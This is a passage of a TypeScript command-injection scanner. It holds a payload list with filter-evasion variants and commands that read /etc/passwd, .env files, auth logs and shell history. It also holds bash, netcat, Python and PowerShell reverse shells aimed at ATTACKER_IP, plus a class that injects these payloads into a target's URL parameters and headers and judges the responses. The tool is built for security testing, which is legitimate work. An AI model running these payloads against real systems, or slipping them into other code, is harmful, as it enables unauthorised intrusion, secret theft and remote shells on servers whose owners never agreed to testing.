    id: 'cmdi-enc-012',
    payload: '; w"h"oami',
    category: 'encoded',
    subcategory: 'mid-word-quotes',
    platform: ['linux'],
    description: 'Quotes inside command name',
    severity: 'high',
    command: 'whoami',
    blind: false,
    oobCapable: false,
    outputPatterns: [/(root|admin)/i]
  },
  {
    id: 'cmdi-enc-013',
    payload: '; wh$@oami',
    category: 'encoded',
    subcategory: 'variable-insertion',
    platform: ['linux'],
    description: '$@ null insertion',
    severity: 'high',
    command: 'whoami',
    blind: false,
    oobCapable: false,
    outputPatterns: [/(root|admin)/i]
  },
  {
    id: 'cmdi-enc-014',
    payload: '; wh\\oami',
    category: 'encoded',
    subcategory: 'escaped-char',
    platform: ['linux'],
    description: 'Escaped char bypass',
    severity: 'high',
    command: 'whoami',
    blind: false,
    oobCapable: false,
    outputPatterns: [/(root|admin)/i]
  },
  {
    id: 'cmdi-enc-015',
    payload: '; echo WHOAMI=`whoami`',
    category: 'encoded',
    subcategory: 'env-var-output',
    platform: ['linux'],
    description: 'Output captured to env var display',
    severity: 'high',
    command: 'whoami',
    blind: false,
    oobCapable: false,
    outputPatterns: [/WHOAMI=(root|admin)/i]
  },

  // ==========================================================================
  // DATA EXTRACTION PAYLOADS
  // ==========================================================================
  {
    id: 'cmdi-data-001',
    payload: '; cat /etc/passwd | grep root',
    category: 'data-extraction',
    subcategory: 'grep-root',
    platform: ['linux'],
    description: 'Extract root entry from passwd',
    severity: 'critical',
    command: 'cat /etc/passwd | grep root',
    blind: false,
    oobCapable: false,
    outputPatterns: [/root:x:0:0:/]
  },
  {
    id: 'cmdi-data-002',
    payload: '; find / -name "*.env" -type f 2>/dev/null | head -5',
    category: 'data-extraction',
    subcategory: 'find-env-files',
    platform: ['linux'],
    description: 'Find .env files containing secrets',
    severity: 'critical',
    command: 'find .env files',
    blind: false,
    oobCapable: false,
    outputPatterns: [/\.env\b/, /home/i, /var\/www/i, /opt/i]
  },
  {
    id: 'cmdi-data-003',
    payload: '; cat /var/log/auth.log 2>/dev/null | tail -10',
    category: 'data-extraction',
    subcategory: 'auth-log',
    platform: ['linux'],
    description: 'Read authentication logs',
    severity: 'high',
    command: 'cat auth.log',
    blind: false,
    oobCapable: false,
    outputPatterns: [/Accepted|Failed|Invalid/i, /(sshd|login|sudo)/i]
  },
  {
    id: 'cmdi-data-004',
    payload: '; env',
    category: 'data-extraction',
    subcategory: 'environment-vars',
    platform: ['linux'],
    description: 'Dump environment variables',
    severity: 'critical',
    command: 'env',
    blind: false,
    oobCapable: false,
    outputPatterns: [/^[A-Z_]+=[\/\w.:.-]+$/m, /PATH=/i, /HOME=/i, /DB_|API_|SECRET_|KEY_/i]
  },
  {
    id: 'cmdi-data-005',
    payload: '; printenv',
    category: 'data-extraction',
    subcategory: 'printenv',
    platform: ['linux'],
    description: 'Alternative env dump',
    severity: 'high',
    command: 'printenv',
    blind: false,
    oobCapable: false,
    outputPatterns: [/^[A-Z_]+=/m, /PATH=|HOME=|USER=/i]
  },
  {
    id: 'cmdi-data-006',
    payload: '; set',
    category: 'data-extraction',
    subcategory: 'set-command',
    platform: ['windows'],
    description: 'Windows environment variables',
    severity: 'high',
    command: 'set',
    blind: false,
    oobCapable: false,
    outputPatterns: [/[A-Z]+=[^\s]+/i, /USERNAME=|COMPUTERNAME=|OS=/i]
  },
  {
    id: 'cmdi-data-007',
    payload: '; history',
    category: 'data-extraction',
    subcategory: 'command-history',
    platform: ['linux'],
    description: 'Command history exposure',
    severity: 'high',
    command: 'history',
    blind: false,
    oobCapable: false,
    outputPatterns: [/^\s*\d+\s+/m, /(ssh|ftp|mysql|sudo|cat)/i]
  },
  {
    id: 'cmdi-data-008',
    payload: '; cat ~/.bash_history 2>/dev/null | tail -20',
    category: 'data-extraction',
    subcategory: 'bash-history-file',
    platform: ['linux'],
    description: 'Read bash history file',
    severity: 'high',
    command: 'cat .bash_history',
    blind: false,
    oobCapable: false,
    outputPatterns: [/(ssh|cd |cat |sudo |vim |nano )/i]
  },
  {
    id: 'cmdi-data-009',
    payload: '; crontab -l 2>/dev/null',
    category: 'data-extraction',
    subcategory: 'crontab-list',
    platform: ['linux'],
    description: 'List cron jobs',
    severity: 'medium',
    command: 'crontab -l',
    blind: false,
    oobCapable: false,
    outputPatterns: [/[*0-9]\s+[*0-9]/, /\/(usr|opt|home)\//i]
  },
  {
    id: 'cmdi-data-010',
    payload: '; iptables -L -n 2>/dev/null | head -10',
    category: 'data-extraction',
    subcategory: 'iptables-rules',
    platform: ['linux'],
    description: 'Firewall rules disclosure',
    severity: 'medium',
    command: 'iptables -L',
    blind: false,
    oobCapable: false,
    outputPatterns: [/ACCEPT|DROP|REJECT/i, /tcp|udp|icmp/i, /dpt:\d+/i]
  },

  // ==========================================================================
  // REVERSE SHELL INDICATORS (Detection Only)
  // ==========================================================================
  {
    id: 'cmdi-shell-001',
    payload: '; bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1',
    category: 'reverse-shell',
    subcategory: 'bash-tcp',
    platform: ['linux'],
    description: 'Bash reverse shell indicator',
    severity: 'critical',
    command: 'bash reverse shell',
    blind: true,
    oobCapable: true,
    expectedDelayMs: 3000
  },
  {
    id: 'cmdi-shell-002',
    payload: '| nc ATTACKER_IP 4444 -e /bin/sh',
    category: 'reverse-shell',
    subcategory: 'nc-reverse',
    platform: ['linux'],
    description: 'Netcat reverse shell indicator',
    severity: 'critical',
    command: 'nc reverse shell',
    blind: true,
    oobCapable: true,
    expectedDelayMs: 3000
  },
  {
    id: 'cmdi-shell-003',
    payload: '; python3 -c "import socket,subprocess;s=socket.socket();s.connect((\"ATTACKER_IP\",4444));[s.send(subprocess.check_output(cmd,shell=True)) for cmd in iter(s.recv,\"b\")]""',
    category: 'reverse-shell',
    subcategory: 'python-reverse',
    platform: ['linux'],
    description: 'Python reverse shell indicator',
    severity: 'critical',
    command: 'python reverse shell',
    blind: true,
    oobCapable: true,
    expectedDelayMs: 3000
  },
  {
    id: 'cmdi-shell-004',
    payload: '& powershell -NoP -NonI -W Hidden -Exec Bypass -Command New-Object System.Net.Sockets.TCPClient("ATTACKER_IP",4444);$stream=$client.GetStream();&([byte[]](0..65535|%0){$i++});while(($i=$stream.Read($bytes,0,$bytes.Length)) -ne 0){;$data=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);$sendback=(iex $data 2>&1 | Out-String );$sendback2=$sendback+"PS "+(pwd).Path+"> ";$sendbyte=([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length)}',
    category: 'reverse-shell',
    subcategory: 'powershell-reverse',
    platform: ['windows'],
    description: 'PowerShell reverse shell indicator',
    severity: 'critical',
    command: 'powershell reverse shell',
    blind: true,
    oobCapable: true,
    expectedDelayMs: 5000
  },

  // ==========================================================================
  // HEADER-BASED INJECTION
  // ==========================================================================
  {
    id: 'cmdi-header-001',
    payload: '; id',
    category: 'header-based',
    subcategory: 'user-agent-inject',
    platform: ['linux'],
    description: 'User-Agent header injection',
    severity: 'high',
    command: 'id',
    blind: false,
    oobCapable: false,
    outputPatterns: [/uid=\d+\(/i]
  },
  {
    id: 'cmdi-header-002',
    payload: '; whoami',
    category: 'header-based',
    subcategory: 'referer-inject',
    platform: ['linux'],
    description: 'Referer header injection',
    severity: 'high',
    command: 'whoami',
    blind: false,
    oobCapable: false,
    outputPatterns: [/(root|admin)/i]
  },
  {
    id: 'cmdi-header-003',
    payload: '; uname -a',
    category: 'header-based',
    subcategory: 'cookie-inject',
    platform: ['linux'],
    description: 'Cookie header injection',
    severity: 'medium',
    command: 'uname -a',
    blind: false,
    oobCapable: false,
    outputPatterns: [/Linux|Darwin|FreeBSD/i]
  },
  {
    id: 'cmdi-header-004',
    payload: '& type C:\\Windows\\win.ini',
    category: 'header-based',
    subcategory: 'x-forwarded-inject',
    platform: ['windows'],
    description: 'X-Forwarded-For header injection',
    severity: 'high',
    command: 'type win.ini',
    blind: false,
    oobCapable: false,
    outputPatterns: [/\[fonts\]/i]
  }
];

// ============================================================================
// CMD Injection Scanner Class - Production Implementation
// ============================================================================

class CMDInjectionScanner {
  private timeout: number = 20000;
  private timeThreshold: number = 4000;

  constructor() {
    console.log(`[CMDi Scanner] Initialized with ${CMD_PAYLOADS.length} payloads`);
  }

  /**
   * Establish baseline response from target
   * Critical for accurate timing-based detection
   */
  private async establishBaseline(
    targetUrl: string,
    method: string = 'GET',
    customHeaders?: Record<string, string>
  ): Promise<BaselineResult> {
    const startTime = Date.now();
    
    try {
      const controller = new AbortController();
      const timeoutId = setTimeout(() => controller.abort(), this.timeout);

      const response = await fetch(targetUrl, {
        method,
        headers: {
          'Accept': '*/*',
          'User-Agent': 'SecurityAudit/1.0 CMDi-Baseline',
          ...customHeaders
        },
        signal: controller.signal,
        redirect: 'manual'
      });

      const body = await response.text();
      const responseTime = Date.now() - startTime;
      clearTimeout(timeoutId);

      // Try to detect platform from baseline response
      const platformHint = this.detectPlatformFromResponse(body, response.headers);

      return {
        statusCode: response.status,
        responseTimeMs: responseTime,
        bodyLength: body.length,
        bodyHash: this.simpleHash(body),
        headers: Object.fromEntries(response.headers.entries()),
        platformHint
      };
    } catch (error) {
      return {
        statusCode: 0,
        responseTimeMs: Date.now() - startTime,
        bodyLength: 0,
        bodyHash: 'error',
        headers: {}
      };
    }
  }

  /**
   * Simple hash function for body comparison
   */
  private simpleHash(str: string): string {
    let hash = 0;
    for (let i = 0; i < Math.min(str.length, 1000); i++) {
      const char = str.charCodeAt(i);
      hash = ((hash << 5) - hash) + char;
      hash = hash & hash;
    }
    return hash.toString(16);
  }

  /**
   * Detect target OS platform from response content
   */
  private detectPlatformFromResponse(body: string, headers: Headers): string | undefined {
    // Check server header
    const server = headers.get('server') || '';
    const poweredBy = headers.get('x-powered-by') || '';
    
    const serverStr = `${server} ${poweredBy} ${body.substring(0, 2000)}`.toLowerCase();

    // Windows indicators
    if (/win|iis|asp\.net|microsoft|\.aspx?/i.test(serverStr)) {
      return 'windows';
    }

    // Linux/Unix indicators  
    if (/linux|unix|apache|nginx|php|python|ruby|node/i.test(serverStr)) {
      return 'linux';
    }

    // Check body for more specific indicators
    if (/\\Users\\|C:\\\\|\\\\Server/i.test(body)) {
      return 'windows';
    }

    if (/(\/home\/|\/var\/|\/etc\/|\/usr\/|root@|bash:)/i.test(body)) {
      return 'linux';
    }

    return undefined;
  }

  /**
   * Execute single CMD injection test with real HTTP request
   */
  private async executeCMDITest(
    targetUrl: string,
    paramName: string,
    paramValue: string,
    payload: CmdTestPayload,
    method: string = 'GET',
    customHeaders?: Record<string, string>,
    baseline?: BaselineResult,
    oobCallbackUrl?: string
  ): Promise<CMDTestResult> {
    const testStartTime = Date.now();

    try {
      // Construct test URL with payload injected
      const url = new URL(targetUrl);
      
      // Process OOB callback URL placeholder
      let processedPayload = payload.payload;
      if (oobCallbackUrl && payload.oobCapable) {
        processedPayload = processedPayload.replace('${CALLBACK_URL}', oobCallbackUrl);
        
        // Extract hostname for DNS-based OOB
        try {
          const cbUrl = new URL(oobCallbackUrl);
          processedPayload = processedPayload.replace('${CALLBACK_HOST}', cbUrl.hostname);
        } catch {
          // Use as-is if not a valid URL
          processedPayload = processedPayload.replace('${CALLBACK_HOST}', oobCallbackUrl);
        }
      }

      // For header-based tests, we'll modify headers instead
      if (payload.category === 'header-based') {
        // Headers will be modified below
      } else {
        // Inject payload into parameter value
        url.searchParams.set(paramName, paramValue + processedPayload);
      }

      const testUrl = url.toString();
      
      // Calculate appropriate timeout based on payload type
      const testTimeout = payload.blind 
        ? (payload.expectedDelayMs || 5000) + 8000 
        : this.timeout;

      const controller = new AbortController();
      const timeoutId = setTimeout(() => controller.abort(), testTimeout);

      // Build headers
      const headers: Record<string, string> = {
        'Accept': '*/*',
        'User-Agent': 'SecurityAudit/1.0 CMDi-Test',
        ...customHeaders
      };

      // Header-based injection
      if (payload.category === 'header-based') {
        switch (payload.subcategory) {
          case 'user-agent-inject':
            headers['User-Agent'] = processedPayload;
            break;
          case 'referer-inject':
            headers['Referer'] = processedPayload;
            break;
          case 'cookie-inject':
            headers['Cookie'] = `session=test;${processedPayload}`;
            break;
          case 'x-forwarded-inject':
            headers['X-Forwarded-For'] = processedPayload;
            break;
        }
      }

      const response = await fetch(testUrl, {
        method,
        headers,
        signal: controller.signal,
        redirect: 'manual'
      });

      const body = await response.text();
      const responseTime = Date.now() - testStartTime;
      clearTimeout(timeoutId);

      const result: CMDTestResult = {
        payloadId: payload.id,
        payload: processedPayload,
        url: testUrl,
        parameter: paramName,
        statusCode: response.status,
        responseTimeMs: responseTime,
        bodyLength: body.length,
        bodySnippet: body.substring(0, 1500),
        headers: Object.fromEntries(response.headers.entries()),
        isVulnerable: false,
        confidence: 0,
        evidence: '',
        detectionMethod: 'output'
      };

      // Run comprehensive detection analysis
      const detection = this.analyzeCMDIResponse(result, payload, baseline);
      
      return {
        ...result,
        ...detection
      };

    } catch (error) {
      const responseTime = Date.now() - testStartTime;
      const errorMessage = error instanceof Error ? error.message : 'Unknown error';

      const result: CMDTestResult = {
        payloadId: payload.id,
        payload: payload.payload,
        url: targetUrl,
        parameter: paramName,
        statusCode: 0,
        responseTimeMs: responseTime,
        bodyLength: 0,
        bodySnippet: '',
        headers: {},
        error: errorMessage,
        isVulnerable: false,
        confidence: 0,
        evidence: '',
        detectionMethod: 'error-message'
      };

      // Analyze errors for vulnerability indicators
      const errorDetection = this.analyzeErrorForCMDI(error, payload, responseTime, baseline);
      
      return {
        ...result,
        ...errorDetection
      };
    }
  }

  /**
   * Analyze response for command injection indicators
   */
  private analyzeCMDIResponse(
    result: CMDTestResult,
    payload: CmdTestPayload,
    baseline?: BaselineResult
  ): Partial<CMDTestResult> {

    const body = result.bodySnippet;

    // ========================================================================
    // 1. OUTPUT PATTERN MATCHING (Highest Confidence)
    // ========================================================================
    if (!payload.blind && payload.outputPatterns && payload.outputPatterns.length > 0) {
      for (const pattern of payload.outputPatterns) {
        if (pattern.test(body)) {
          const match = body.match(pattern)?.[0]?.substring(0, 100) || '';
          
          // Detect platform from successful match
          const detectedPlatform = this.detectPlatformFromOutput(body, payload.platform);
          
          return {
            isVulnerable: true,
            confidence: 0.95,
            evidence: `Command output detected: ${match}`,
            detectionMethod: 'output',
            detectedPlatform
          };
        }
      }
    }

    // ========================================================================
    // 2. GENERIC OUTPUT PATTERNS (Even without specific patterns)
    // ========================================================================
    if (!payload.blind) {
      const genericDetection = this.detectGenericCommandOutput(body, payload.command);
      if (genericDetection.detected) {
        return {
          isVulnerable: true,
          confidence: genericDetection.confidence,
          evidence: genericDetection.evidence,
          detectionMethod: 'output',
          detectedPlatform: genericDetection.platform
        };
      }
    }

    // ========================================================================
    // 3. ERROR MESSAGE ANALYSIS (Command Execution Errors)
    // ========================================================================
    const errorDetection = this.detectExecutionErrors(body, payload);
    if (errorDetection.detected) {
      return {
        isVulnerable: true,
        confidence: errorDetection.confidence,
        evidence: errorDetection.evidence,
        detectionMethod: 'error-message',
        detectedPlatform: errorDetection.platform
      };
    }

    // ========================================================================
    // 4. TIMING-BASED BLIND DETECTION (Real Analysis)
    // ========================================================================
    if (payload.blind && baseline) {
      const timingAnalysis = this.analyzeTiming(result.responseTimeMs, baseline.responseTimeMs, payload);
      if (timingAnalysis.isVulnerable) {
        return {
          isVulnerable: true,
          confidence: timingAnalysis.confidence,
          evidence: timingAnalysis.evidence,
          detectionMethod: 'timing',
          timeDifferenceMs: timingAnalysis.timeDiff
        };
      }
    }

    // Also check timing without baseline for obvious delays
    if (payload.blind && !baseline) {
      const expectedDelay = payload.expectedDelayMs || 5000;
      if (result.responseTimeMs > expectedDelay * 0.65) {
        return {
          isVulnerable: true,
          confidence: 0.70,
          evidence: `Significant delay (${result.responseTimeMs}ms vs normal <2000ms) indicates possible command execution`,
          detectionMethod: 'timing',
          timeDifferenceMs: result.responseTimeMs - 1000 // Assume ~1s normal
        };
      }
    }

    // ========================================================================
    // 5. BEHAVIORAL ANALYSIS (Response Changes)
    // ========================================================================
    if (baseline && !payload.blind) {
      // Significant body length change could indicate command output appended
      const lengthDiff = result.bodyLength - baseline.bodyLength;
      if (Math.abs(lengthDiff) > 50 && result.statusCode === baseline.statusCode) {
        // Body changed significantly but status stayed same
        const hasNewContent = this.hasNewContent(result.bodySnippet, baseline.bodyHash);
        if (hasNewContent) {
          return {
            isVulnerable: true,
            confidence: 0.58,
            evidence: `Response body changed by ${lengthDiff} bytes compared to baseline`,
            detectionMethod: 'behavioral'
          };
        }
      }
    }

    // ========================================================================
    // 6. STATUS CODE CHANGES
    // ========================================================================
    if (baseline && result.statusCode !== baseline.statusCode) {
      // Some commands cause different status codes when they execute
      if ([200, 201, 202].includes(result.statusCode) && ![200, 201, 202].includes(baseline.statusCode)) {
        return {
          isVulnerable: true,
          confidence: 0.52,
          evidence: `Status code changed from ${baseline.statusCode} to ${result.statusCode} after injection`,
          detectionMethod: 'status-code'
        };
      }
    }

    return { isVulnerable: false, confidence: 0, evidence: '', detectionMethod: 'output' };
  }

  /**
   * Detect generic command output patterns
   */
  private detectGenericCommandOutput(
    body: string,
    command: string
  ): { detected: boolean; confidence: number; evidence: string; platform?: string } {
    
    // Unix/Linux command outputs
    const unixOutputs: Array<{ patterns: RegExp[]; cmd: string; desc: string }> = [
      { patterns: [/uid=\d+\([\w-]+\)\s+gid=\d+/], cmd: 'id', desc: 'id command output format' },
      { patterns: [/(root|daemon|bin|sys|games|man|mail|news|uucp|proxy|www-data|backup|list|irc|gnats|nobody)/], cmd: 'whoami', desc: 'Unix username in output' },
      { patterns: [/^[\w-]+:x:\d+:\d+:[\w]*:[\w/]*:\/[\w]*:[\w/]*$/m], cmd: 'passwd', desc: '/etc/passwd line format' },
      { patterns: [/Linux\s+\d+\.\d+\.\d+[\w.-]*\s+\#\d+-\w+/], cmd: 'uname', desc: 'uname -a output format' },
      { patterns: [/total\s+\d+\s*-/m], cmd: 'ls', desc: 'ls -la output format' },
      { patterns: [/drwx[rwx-]+\s+\d+\s+\w+\s+\w+\s+\d+\s+\w+\s+\d+\s*:?/], cmd: 'ls-long', desc: 'long ls output' },
      { patterns: [/Active Internet Connections/m], cmd: 'netstat', desc: 'netstat output' },
      { patterns: [/PID\s+TTY\s+TIME\s+CMD/m], cmd: 'ps', desc: 'ps output header' },
      { patterns: [/^[A-Z_]+=[\/\w.:.-]+$/m], cmd: 'env', desc: 'Environment variable format' },
      { patterns: [/root@[\w.-]+/], cmd: 'prompt', desc: 'Root prompt style' },
      { patterns: [/VULNERABLE/i], cmd: 'echo', desc: 'Verification string found' },
    ];

    for (const uo of unixOutputs) {
      if (uo.patterns.some(p => p.test(body))) {
        // Make sure it's relevant to the tested command
        if (command.includes(uo.cmd) || uo.cmd === 'prompt' || uo.cmd === 'echo') {
          return {
            detected: true,
            confidence: 0.88,
            evidence: `${uo.desc}: ${body.match(uo.patterns.find(p => p.test(body)))?.[0]?.substring(0, 80)}`,
            platform: 'linux'
          };
        }
      }
    }

    // Windows command outputs
    const windowsOutputs: Array<{ patterns: RegExp[]; cmd: string; desc: string }> = [
      { patterns: [/Windows IP Configuration/i], cmd: 'ipconfig', desc: 'ipconfig header' },
      { patterns: [/OS Name:\s*Windows/i], cmd: 'systeminfo', desc: 'systeminfo OS field' },
      { patterns: [/User accounts for\\s*\\\w+/i], cmd: 'net user', desc: 'net user output' },
      { patterns: [/\[fonts\]/im], cmd: 'win.ini', desc: 'win.ini section header' },
      { patterns: [/for 16-bit app support/im], cmd: 'system.ini', desc: 'system.ini legacy text' },
      { patterns: [/Host Name:\s*\S+/im], cmd: 'hostname', desc: 'hostname output' },
      { patterns: [/Image Name\s+PID\s+Session Name/m], cmd: 'tasklist', desc: 'tasklist header' },
      { patterns: [/Volume Serial Number is\s*[A-F0-9-]+/im], cmd: 'dir', desc: 'dir volume info' },
      { patterns: [/\\[a-z-]+\\/i], cmd: 'whoami-win', desc: 'Windows domain\\user format' },
      { patterns: [/Microsoft Windows \[/i], cmd: 'ver', desc: 'ver command output' },
    ];

    for (const wo of windowsOutputs) {
      if (wo.patterns.some(p => p.test(body))) {
        if (command.includes(wo.cmd) || wo.cmd === 'whoami-win') {
          return {
            detected: true,
            confidence: 0.88,
            evidence: `${wo.desc}: ${body.match(wo.patterns.find(p => p.test(body)))?.[0]?.substring(0, 80)}`,
            platform: 'windows'
          };
        }
      }
    }

    return { detected: false, confidence: 0, evidence: '' };
  }

  /**
   * Detect platform from output content
   */
  private detectPlatformFromOutput(body: string, payloadPlatforms: string[]): string | undefined {
    // Strong Windows indicators
    if (/\\[a-z-]+\\/i.test(body) || /Windows IP Configuration/i.test(body) ||
        /\[fonts\]/i.test(body) || /Volume Serial Number/i.test(body) ||
        /Microsoft Windows/i.test(body) || /User accounts for/i.test(body)) {
      return 'windows';
    }

    // Strong Linux indicators
    if (/uid=\d+\(/i.test(body) || /root:x:0:0:/i.test(body) ||
        /\/bin\/bash/i.test(body) || /total\s+\d+\s*-/m.test(body) ||
        /Linux\s+\d+\./i.test(body) || /Active Internet Connections/i.test(body)) {
      return 'linux';
    }

    return undefined;
  }

  /**
   * Detect command execution error messages
   */
  private detectExecutionErrors(
    body: string,
    payload: CmdTestPayload
  ): { detected: boolean; confidence: number; evidence: string; platform?: string } {
    
    // Unix/Linux error patterns (command was attempted but failed)
    const unixErrors = [
      { pattern: /command not found/i, conf: 0.75, plat: 'linux' as const },
      { pattern: /permission denied/i, conf: 0.72, plat: 'linux' as const },
      { pattern: /cannot execute/i, conf: 0.75, plat: 'linux' as const },
      { pattern: /no such file or directory/i, conf: 0.68, plat: 'linux' as const },
      { pattern: /is a directory/i, conf: 0.60, plat: 'linux' as const },
      { pattern: /operation not permitted/i, conf: 0.70, plat: 'linux' as const },
      { pattern: /access denied/i, conf: 0.65, plat: 'linux' as const },
      { pattern: /not recognized/i, conf: 0.70, plat: 'windows' as const }, // Could be either
      { pattern: /error during execution/i, conf: 0.65, plat: undefined as const },
      { pattern: /syntax error near unexpected token/i, conf: 0.78, plat: 'linux' as const },
      { pattern: /sh:.*:.*not found/i, conf: 0.76, plat: 'linux' as const },
      { pattern: /bash:.*:command not found/i, conf: 0.77, plat: 'linux' as const },
      { pattern: /\/bin\/sh:.*/i, conf: 0.73, plat: 'linux' as const },
      { pattern: /cat:.*: No such file/i, conf: 0.74, plat: 'linux' as const },
      { pattern: /ls: cannot access/i, conf: 0.72, plat: 'linux' as const },
    ];

    // Windows-specific errors
    const windowsErrors = [
      { pattern: /is not recognized as an internal or external command/i, conf: 0.82, plat: 'windows' as const },
      { pattern: /The system cannot find the file specified/i, conf: 0.76, plat: 'windows' as const },
      { pattern: /Access is denied/i, conf: 0.72, plat: 'windows' as const },
      { pattern: /The filename, directory name, or volume label syntax is incorrect/i, conf: 0.75, plat: 'windows' as const },
      { pattern: /'[^']*' is not recognized/i, conf: 0.80, plat: 'windows' as const },
    ];

    // Check all error patterns
    const allErrors = [...unixErrors, ...windowsErrors];
    
    for (const err of allErrors) {
      if (err.pattern.test(body)) {
        const match = body.match(err.pattern)?.[0]?.substring(0, 100) || '';
        
        // Determine platform more confidently
        let platform = err.plat;
        if (!platform) {
          platform = /is not recognized/.test(match) ? 'windows' : 'linux';
        }

        return {
          detected: true,
          confidence: err.conf,
          evidence: `Command execution error message: ${match}`,
          platform
        };
      }
    }

    return { detected: false, confidence: 0, evidence: '' };
  }

  /**
   * Analyze timing data for blind command injection
   * This is REAL timing analysis comparing against baseline
   */
  private analyzeTiming(
    responseTimeMs: number,
    baselineTimeMs: number,
    payload: CmdTestPayload
  ): { isVulnerable: boolean; confidence: number; evidence: string; timeDiff: number } {
    
    const expectedDelay = payload.expectedDelayMs || 5000;
    const timeDiff = responseTimeMs - baselineTimeMs;

    // Calculate how much of the expected delay we observed
    const observedDelayRatio = timeDiff / expectedDelay;

    // If response took significantly longer than baseline
    if (observedDelayRatio >= 0.5 && timeDiff > 2000) {
      // Strong indication of command execution causing delay
      return {
        isVulnerable: true,
        confidence: Math.min(0.92, 0.5 + (observedDelayRatio * 0.42)),
        evidence: `Timing anomaly detected: Response took ${responseTimeMs}ms vs ${baselineTimeMs}ms baseline (+${timeDiff}ms, ${(observedDelayRatio * 100).toFixed(0)}% of expected ${expectedDelay}ms delay)`,
        timeDiff
      };
    }

    // Moderate delay might still indicate something
    if (observedDelayRatio >= 0.35 && timeDiff > 1500) {
      return {
        isVulnerable: true,
        confidence: 0.62,
        evidence: `Moderate delay observed: ${responseTimeMs}ms vs ${baselineTimeMs}ms baseline (+${timeDiff}ms)`,
        timeDiff
      };
    }

    // For very short delays, check if it's suspiciously fast (local command)
    if (responseTimeMs < 300 && baselineTimeMs > 500) {
      // Faster than baseline could mean local command executed quickly
      return {
        isVulnerable: true,
        confidence: 0.55,
        evidence: `Response faster than baseline (${responseTimeMs}ms vs ${baselineTimeMs}ms) - possible local command execution`,
        timeDiff: baselineTimeMs - responseTimeMs
      };
    }

    return { isVulnerable: false, confidence: 0, evidence: '', timeDiff: 0 };
  }

  /**
   * Check if response has new content compared to baseline
   */
  private hasNewContent(body: string, baselineHash: string): boolean {
    const currentHash = this.simpleHash(body);
    return currentHash !== baselineHash && currentHash !== 'error';
  }

  /**
   * Analyze errors for CMDi indicators
   */
  private analyzeErrorForCMDI(
    error: unknown,
    payload: CmdTestPayload,
    responseTime: number,
    baseline?: BaselineResult
  ): Partial<CMDTestResult> {
    
    const errorMsg = error instanceof Error ? error.message : String(error);

    // Timeout on time-based payload is actually what we want!
    if (payload.blind && (errorMsg.includes('abort') || errorMsg.includes('timeout') || errorMsg.includes('AbortError'))) {
      const expectedDelay = payload.expectedDelayMs || 5000;
      if (responseTime > expectedDelay * 0.5) {
        return {
          isVulnerable: true,
          confidence: 0.80,
          evidence: `Timeout after ${responseTime}ms during time-based test (expected ~${expectedDelay}ms delay) - strong indicator of command execution`,
          detectionMethod: 'timing',
          timeDifferenceMs: responseTime - (baseline?.responseTimeMs || 1000)
        };
      }
    }

    // Connection errors that might indicate something
    if (errorMsg.includes('ECONNRESET') || errorMsg.includes('socket hang up')) {
      // Connection reset during test could be caused by command affecting connection
      if (payload.blind && responseTime > 2000) {
        return {
          isVulnerable: true,
          confidence: 0.58,
          evidence: `Connection interrupted after ${responseTime}ms during injection test`,
          detectionMethod: 'behavioral'
        };
      }
    }

    return { isVulnerable: false, confidence: 0, evidence: '', detectionMethod: 'error-message' };
  }

  /**
   * Main scan execution method
   */
  async scan(request: ScanRequest): Promise<ScanResult> {
    const startTime = Date.now();
    
    try {
      console.log(`[CMDi Scanner] Starting scan: ${request.target}`);
      
      // Parse target URL
      let targetUrl: URL;
      try {
        targetUrl = new URL(request.target);
      } catch {
        throw new Error(`Invalid target URL: ${request.target}`);
      }

      // Configure options
      this.timeout = request.timeout || 20000;
      this.timeThreshold = request.timeThreshold || 4000;

      // Step 1: Establish baseline
      console.log('[CMDi Scanner] Establishing baseline response...');
      const baseline = await this.establishBaseline(
        request.target,
        request.method || 'GET',
        request.headers
      );
      console.log(`[CMDi Scanner] Baseline: ${baseline.responseTimeMs}ms, Status: ${baseline.statusCode}, Body: ${baseline.bodyLength} bytes`);
      
      if (baseline.platformHint) {
        console.log(`[CMDi Scanner] Detected platform hint: ${baseline.platformHint}`);
      }

      // Step 2: Select payloads to test
      let payloadsToTest = [...CMD_PAYLOADS];
      
      // Filter by scan types if specified
      if (request.scanTypes && request.scanTypes.length > 0) {
        payloadsToTest = payloadsToTest.filter(p =>
          request.scanTypes!.some(t => p.category.includes(t) || p.subcategory.includes(t))
        );
      }

      // If platform detected, prioritize relevant payloads
      const detectedPlatform = baseline.platformHint || 'both';
      if (detectedPlatform !== 'both') {
        // Sort: matching platform first, then both, then other platform
        payloadsToTest.sort((a, b) => {
          const aScore = a.platform.includes(detectedPlatform as never) ? 0 :
                        a.platform.includes('both') ? 1 : 2;
          const bScore = b.platform.includes(detectedPlatform as never) ? 0 :
                        b.platform.includes('both') ? 1 : 2;
          
          // Then sort by severity
          const sevOrder = { critical: 0, high: 1, medium: 2, low: 3, info: 4 };
          return (aScore + (sevOrder[a.severity] || 5) * 0.1) - 
                 (bScore + (sevOrder[b.severity] || 5) * 0.1);
        });
      } else {
        // Just sort by severity
        payloadsToTest.sort((a, b) => {
          const sevOrder = { critical: 0, high: 1, medium: 2, low: 3, info: 4 };
          return (sevOrder[a.severity] || 5) - (sevOrder[b.severity] || 5);
        });
      }

      // Limit payloads to prevent excessive scanning
      payloadsToTest = payloadsToTest.slice(0, 120);
      console.log(`[CMDi Scanner] Testing ${payloadsToTest.length} payloads`);

      // Step 3: Extract parameters to test
      const paramsToTest = this.extractParameters(targetUrl, request.params);
      
      // Common parameter names to test if none found
      const commonParams = [
        { name: 'q', value: '' },
        { name: 'search', value: '' },
        { name: 'query', value: '' },
        { name: 'input', value: '' },
        { name: 'cmd', value: '' },
        { name: 'command', value: '' },
        { name: 'exec', value: '' },
        { name: 'file', value: '' },
        { name: 'name', value: '' },
        { name: 'ip', value: '' },
        { name: 'host', value: '' },
        { name: 'domain', value: '' },
        { name: 'path', value: '' },
        { name: 'url', value: '' },
        { name: 'dest', value: '' },
        { name: 'target', value: '' },
        { name: 'redirect', value: '' },
        { name: 'uri', value: '' },
        { name: 'page', value: '' },
        { name: 'action', value: '' },
        { name: 'type', value: '' },
        { name: 'user', value: '' },
        { name: 'email', value: '' },
        { name: 'username', value: '' },
        { name: 'id', value: '' },
      ];
      
      const testParams = paramsToTest.length > 0 
        ? paramsToTest 
        : commonParams;

      // Step 4: Execute tests
      const testResults: CMDTestResult[] = [];
      const vulnerabilities: Vulnerability[] = [];

      for (const param of testParams.slice(0, 5)) { // Max 5 params
